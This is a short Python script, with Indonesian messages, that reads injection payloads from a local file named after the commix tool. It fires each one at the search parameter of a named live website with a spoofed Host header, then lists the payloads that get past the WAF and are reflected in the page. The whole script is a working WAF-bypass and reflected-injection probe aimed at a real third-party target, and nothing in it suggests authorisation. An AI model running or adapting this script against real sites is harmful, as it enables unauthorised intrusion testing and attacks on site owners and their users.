import requests

def read_payloads(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            return f.read().splitlines()
    except UnicodeDecodeError:
        print("Error: Gagal membaca file karena encoding yang tidak cocok.")
    except FileNotFoundError:
        print("Error: File tidak ditemukan.")
    return []

def send_request(payload):
    base_url = "https://www.envolvevision.com/search.html"
    headers = {
        "Host": "www.bebas.com",
        "Cookie": "",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:139.0) Gecko/20100101 Firefox/139.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate, br",
        "Referer": "https://www.bebas.com/",
        "Dnt": "1",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-User": "?1",
        "Priority": "u=0, i",
        "Te": "trailers"
    }

    params = {
        "searchTerm": payload
    }

    try:
        response = requests.get(base_url, headers=headers, params=params, timeout=10)
        if response.status_code == 200:
            content = response.text.lower()
            if "request blocked" not in content and "403 error" not in content:
                if payload.lower() in content:
                    print(f"[OK] Payload: {payload} -> Length: {len(response.text)}")
    except requests.exceptions.RequestException as e:
        print(f"Error request dengan payload '{payload}': {e}")

def main():
    file_path = "C:\\Users\\Darel\\commix\\payload.txt"
    payloads = read_payloads(file_path)
    if not payloads:
        print("Tidak ada payload yang ditemukan atau gagal membaca file.")
        return

    for payload in payloads:
        send_request(payload)

if __name__ == "__main__":
    main()
